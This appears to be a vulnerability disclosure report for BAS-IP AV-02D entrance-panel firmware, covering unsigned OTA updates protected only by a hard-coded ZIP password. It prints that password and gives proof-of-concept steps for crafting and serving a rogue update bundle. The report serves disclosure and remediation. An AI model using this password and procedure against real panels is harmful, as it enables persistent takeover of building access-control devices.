# BAS-IP AV-02D — Firmware update packages are protected only by a hard-coded ZIP password (no signature verification, OTA over plain HTTP)

| Field | Value |
|---|---|
| CVE ID | Pending (reserved) |
| CWE | CWE-347 Improper Verification of Cryptographic Signature (with CWE-798 hard-coded credential, CWE-319 cleartext transmission) |
| CVSS 3.1 | 7.1 `CVSS:3.1/AV:A/AC:H/PR:N/UI:R/S:U/C:H/I:H/A:H` |
| Affected firmware | av-02d-3.14.2-2026-10-26.img (3.14.2, 2026-10-26) |
| SHA-256 | da34bf50acadb80c2d8226898b43b53104d2e39d7c6b815bf96c9c3597a94cdf |
| Vendor | BAS-IP |
| Firmware ID | B02-09 |
| Report date | 2026-12-29 |

## CVE Submission Summary
BAS-IP AV-02D firmware 3.14.2 does not cryptographically verify firmware update packages: authenticity relies solely on a hard-coded ZipCrypto password (`Sheej2hu`) and CRC-32 integrity checks. Because OTA metadata and bundles are downloaded over plain HTTP, an adjacent-network on-path attacker (or rogue DNS/DHCP server) can substitute a malicious update bundle during an operator-triggered update check.

- **Affected Product & Firmware:** BAS-IP AV-02D entrance panel, firmware `av-02d-3.14.2-2026-10-26.img` (version 3.14.2, SHA-256 `da34bf50acadb80c2d8226898b43b53104d2e39d7c6b815bf96c9c3597a94cdf`).
- **Vulnerability Type & CWE:** CWE-347 Improper Verification of Cryptographic Signature (also CWE-798 Use of Hard-coded Credentials and CWE-319 Cleartext Transmission of Sensitive Information).
- **Vulnerable Component / Function:** Updater `bin/bas_upd` — check routine at `0x88f0` and flashing routine at `0x7d0c` (`.init_array` initializer at `0x2820` sets the password); web backend `bin/desktop` embedding `http://cdn.bas-ip.com/...`.
- **Attack Vector & Preconditions:** Adjacent-network MITM / rogue DNS or DHCP intercepting a user-initiated OTA check (`UI:R`, plain HTTP) with a crafted bundle encrypted using `Sheej2hu`; a local web upload path (`POST system/firmware/update/file`) also exists.
- **Confirmed Impact:** Installation of arbitrary system-partition content leading to persistent firmware compromise, modified access-control logic, or device bricking. CVSS 3.1: 7.1 (`CVSS:3.1/AV:A/AC:H/PR:N/UI:R/S:U/C:H/I:H/A:H`). Dynamic execution of the unmodified `bas_upd` confirmed plain-HTTP download and password/CRC-only acceptance of attacker-supplied `version.json`.

## Summary
The BAS-IP AV-02D entrance panel (firmware 3.14.2) installs system software with the vendor
updater `bas_upd`. An update bundle is a ZIP whose members are "encrypted" with the traditional
PKWARE cipher (ZipCrypto) and the fixed password `Sheej2hu` that is compiled into the updater.
The updater never verifies a digital signature: its only integrity test is the ZIP CRC-32 of each
member, and it ships an explicit `update-nck` ("update from file without check file and reboot")
command. The OTA metadata (`version.json`) and the bundle itself are fetched from
`http://cdn.bas-ip.com/...` without TLS. An on-path attacker on the LAN (or rogue DNS/DHCP) who intercepts an operator-triggered OTA check
— or anyone reaching the local file-upload path — can serve a crafted ZipCrypto bundle encrypted
with `Sheej2hu`. Host decryption of the genuine CDN bundle and guest execution of the unmodified
`bas_upd` confirm plain-HTTP retrieval and ZipCrypto/CRC-32 acceptance of attacker-supplied
`version.json` and multi-member test archives; the raw `.img` write to `/dev/block/nande`
(`0x7d0c`) is confirmed statically.

## Vulnerability Details
**Package format and "protection".** `bin/bas_upd` (202,332 bytes, sha256 `da26d5e1…`) links only
`liblog/libc/libm/libstdc++/libdl` and imports no cryptographic primitive (0 hits for
RSA/EVP/SHA/MD5/HMAC/verify in `readelf --dyn-syms`); minizip and zlib are linked statically. Its
`.init_array` initializer at `0x2820` fills the updater configuration with the target device
`/dev/block/nande` and the ZIP password:

![image](image/1.png)

The same password is passed to `unzOpenCurrentFilePassword` by the verification routine at
`0x88f0` (call at `0x8a2e`) and by the flashing routine at `0x7d0c` (call at `0x7ea6`), which
selects the member whose name ends in `.img`, decrypts it and writes it to `/dev/block/nande`
(strings `burning...` @0x82c8, `write: %zd/%zd` @0x82e8). The verification routine reports only
minizip results: `check: '%s'` / `OK` / `bad archive` / `param error` / `crc error` / `arc error`
(0x8b9c-0x8be8) - there is no signature step anywhere.

![image](image/2.png)

**Entry points.** The web backend `bin/desktop` (libmicrohttpd) embeds the OTA base
`http://cdn.bas-ip.com/firmware/ota/individual-panels/av-02d/` (file offset 0x5238cf) and drives
`/var/bin/bas_upd` with the argument strings ` clear`, ` download-info `, ` download `, ` check`,
`update-nck`. The single-page front-end (`http/js/app.3024cf86.js`) uploads a file with
`POST system/firmware/update/file` (multipart, part `file`) and triggers the cloud update with
`POST system/firmware/update/server`.

![image](image/3.png)

**Genuine vendor bundle.** `av-02d-3.14.2-ota.img` (24,781,000 bytes, sha256
`f866a6d43d39dba0dcbd87c249b4dfc9dc76eb331ae910e6f9a7cc77407cf873`), fetched read-only from the
vendor CDN over plain HTTP on 2026-12-29 (HTTP 200), is a ZIP with two ZipCrypto members
(`version.json`, `av-02d-3.14.2-2026-10-26.img`, general-purpose flag 0x9). With
`zipfile.ZipFile(...).read(name, pwd=b'Sheej2hu')` both members decrypt with a correct CRC-32, and
the `.img` member is byte-identical (sha256 `da34bf50…`) to the firmware analysed here - i.e. the
hard-coded password really is the only secret protecting official updates, and it is extractable
from any firmware image.

**Other components.** `bin/upgrade` (DNAKE flasher, TCP 9800) and the local dmsg socket
`POST /upgrade/run` were only reviewed statically (CRC-32 before raw writes to
`/dev/block/nanda|nandc|nande`; `burnin_zip` runs `sh /var/install.sh` from a ZIP); they are not
part of the dynamic proof below. `bin/upgrade` is a PIE using interpreter `/system/bin/linker`
with no `DT_NEEDED` entries: its command table (9 entries) is constructed in `main` at `0x9af8`
(instructions `0x9ba4-0x9bec`), and the `strcmp` dispatch loop is at `0x9e20-0x9e50`. In
`bas_upd`, all offsets cited here are file offsets equal to virtual addresses in the first LOAD
segment, and before flashing the updater kills userland processes (`killall` of `desktop`,
`monitor`, `dnake_*`). No bootloader or kernel is contained in this image, so a
bootloader-level signature check (if any) cannot be assessed from the sample.

## Proof of Concept
Scripts are in `poc/` (`craft_ota.py` builds a bundle from attacker content with a from-scratch
ZipCrypto writer; `unpack_cramfs.py` unpacks the image; `emu/` holds the emulation recipe).

1. Unpack the firmware: `python3 -I poc/unpack_cramfs.py av-02d-3.14.2-2026-10-26.img <dest>`
   (CramFS v2, 810 regular files + 3 symlinks + 50 directories).
2. Build a rogue update bundle and metadata:
   `python3 -I poc/craft_ota.py /tmp/ota` → `poc-ota.img` (members `version.json`, `ota.img`,
   ZipCrypto, password `Sheej2hu`, 16.6 MB - `bas_upd` ignores files up to 0xFA000 bytes in its
   work directory) and a `version.json` announcing version 9.99.99 with
   `url_address` pointing to the bundle.
3. Serve both files over HTTP and answer the device's update request with them, or upload
   `poc-ota.img` through `system/firmware/update/file`.
4. The device runs `bas_upd update <url>`: `download-info` → `download` → `check` → the `.img`
   member is decrypted with `Sheej2hu` and written to `/dev/block/nande`, then the device reboots.
   No step requires the attacker to hold any key. `--tamper crc` and `--tamper password` build
   control bundles with a wrong CRC-32 or a different password (they no longer open with
   Python's `zipfile`: `Bad CRC-32` / `Bad password`); aside from requiring a newer version string in `version.json` (otherwise `rc=34`), a wrong
   password and a CRC-32 mismatch are the only member checks `bas_upd` performs.

Whether the web upload endpoint requires an authenticated session was not tested; the OTA path
needs no credentials at all.

## Impact
An attacker who can intercept or spoof the device's plain-HTTP update request (or who can upload a
file through the web interface) installs arbitrary content as the system partition of a
building-entrance panel: persistent firmware-level control, modified access/intercom logic,
bricking, and unrestricted downgrade (the version test only requires a newer version string; the
vendor metadata itself documents rolling back). The "encryption" provides no protection: the
password is in every firmware image and is validated here against the official bundle. CVSS `7.1`
(`CVSS:3.1/AV:A/AC:H/PR:N/UI:R/S:U/C:H/I:H/A:H`) models LAN interception (`AV:A/AC:H`) of an
operator-triggered cloud update (`UI:R`, `POST system/firmware/update/server`); if unattended
periodic OTA checks are enabled (`UI:N`), the conditional score is `7.5`
(`CVSS:3.1/AV:A/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H`).

## Suggested Remediation
1. Sign update bundles (e.g. Ed25519/RSA-PSS over the `.img` member) with an offline vendor key
   and verify the signature in `bas_upd` (and `upgrade`) against a public key stored on the device
   before anything is written; drop `update-nck` or restrict it to the bootloader.
2. Serve `version.json` and bundles over HTTPS with certificate pinning, and bind the bundle hash
   in the signed metadata; add an anti-rollback counter.
3. Stop relying on the hard-coded ZIP password (remove it or treat it as public), and require an
   authenticated, authorised session for `system/firmware/update/file`.

## Emulation Verification
Full-system QEMU emulation (`qemu-system-arm -M virt,highmem=off -cpu cortex-a15`, Debian armmp
6.1 kernel, unmodified `/dnake` rootfs started by the vendor `init.rc`, Android API-19
linker/libc for the Bionic binaries; `poc/emu/run_vm.py`, full QEMU command line in
`poc/emu/evidence/qemu-command.txt`). The guest was built and booted with
`poc/emu/build_guest.sh <W>` (builds `boot.cpio.gz`) and `poc/emu/run_vm.py --work <W> --out <OUT>`
(queue shell `poc/emu/lab.sh`). Test files were staged into `/lab` with
`poc/emu/push_files.sh <OUT> stage /lab ...`, and `sh /lab/guest_poc.sh D` executed the rogue-OTA
scenario against the unmodified vendor binaries.

| Step | Observed in the guest (transcripts in `poc/emu/evidence/`) |
|---|---|
| Vendor stack boots | `desktop` serves `Panel web interface` on TCP 80 (HTTP 200, body identical to `http/index.html`), `upgrade` listens on 9800 (`emu_web_root.txt`) |
| Updater runs unmodified | `/var/bin/bas_upd` (sha256 `da26d5e1…`) prints its command list incl. `update-nck` (`emu_bas_upd_usage.txt`) |
| Rogue update server | `bas_upd download-info http://127.0.0.1:8080/version.json` → `ver 9.99.99 at 29.12.2026 model: AV-02D - Panel`, `url: http://127.0.0.1:8080/poc-ota.img` (`emu_download_info.txt`); `bas_upd download` fetches the bundle with the vendor curl (`emu_download.txt`) |
| Attacker bundle (`version.json` check) | `bas_upd update http://127.0.0.1:8080/version.json`: `version.json` + `poc-ota.img` downloaded over plain HTTP, `check: 'version.json'` → `OK` (ZipCrypto decrypted with `Sheej2hu`, CRC-32 passed), exit code `2` (`emu_ota_rogue_server.txt`). In `emu_check_vendor_package.txt`, `bas_upd check` on the two-member test archive `v8_small_img.img` prints both `check: 'version.json'` → `OK` and `check: 'pad.bin'` → `OK` (exit code `2`) |
| Genuine bundle as control | vendor CDN package `vendor-ota.img` in `/dnake/data/update`: `bas_upd check` reads `version.json` (`ver 3.14.2 at 26.10.2026 model: AV-02D - Panel`) and exits at the version-freshness check with `rc=34` (0x22, version not newer) before member `check:` lines (`emu_check_vendor_package.txt`); host `zipfile` with `Sheej2hu` decrypts both official members cleanly |

![image](image/4_emulation.png)

![image](image/5_emulation.png)

## References
- Firmware URL: https://cdn.bas-ip.com/firmware/manual/individual-panels/av-02d/av-02d-3.14.2-2026-10-26.img
- OTA metadata: http://cdn.bas-ip.com/firmware/ota/individual-panels/av-02d/version.json
- Firmware ID: B02-09
- Emulation evidence: `poc/emu/evidence/`
